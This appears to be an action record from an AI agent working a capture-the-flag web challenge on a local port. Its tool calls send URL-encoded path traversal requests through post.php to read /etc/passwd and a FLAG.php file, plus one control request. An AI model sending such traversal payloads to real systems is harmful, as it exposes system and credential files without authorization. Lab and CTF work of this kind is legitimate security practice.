# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"enc_dots_passwd","params":{"max-body-size":500,"packet":"GET /post.php?id=%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n","timeout":15},"reason":"全编码点号穿越：原串不含 .. 字面，验证过滤是否在于解码前","tool_name":"do_http_request"},{"identifier":"enc_dots_flag_single","params":{"max-body-size":500,"packet":"GET /post.php?id=%2e%2e%2fFLAG.php HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n","timeout":15},"reason":"编码点号上一级直接包含 FLAG.php","tool_name":"do_http_request"},{"identifier":"enc_dots_flag_deep","params":{"max-body-size":500,"packet":"GET /post.php?id=%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fFLAG.php HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n","timeout":15},"reason":"编码点号四级到根目录包含 FLAG.php","tool_name":"do_http_request"},{"identifier":"enc_dots_about_control","params":{"max-body-size":500,"packet":"GET /post.php?id=%2e%2e%2fabout.php HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n","timeout":15},"reason":"对照组：编码点号包含已知父目录文件","tool_name":"do_http_request"}],"identifier":"encoded_dots_traversal"}
```

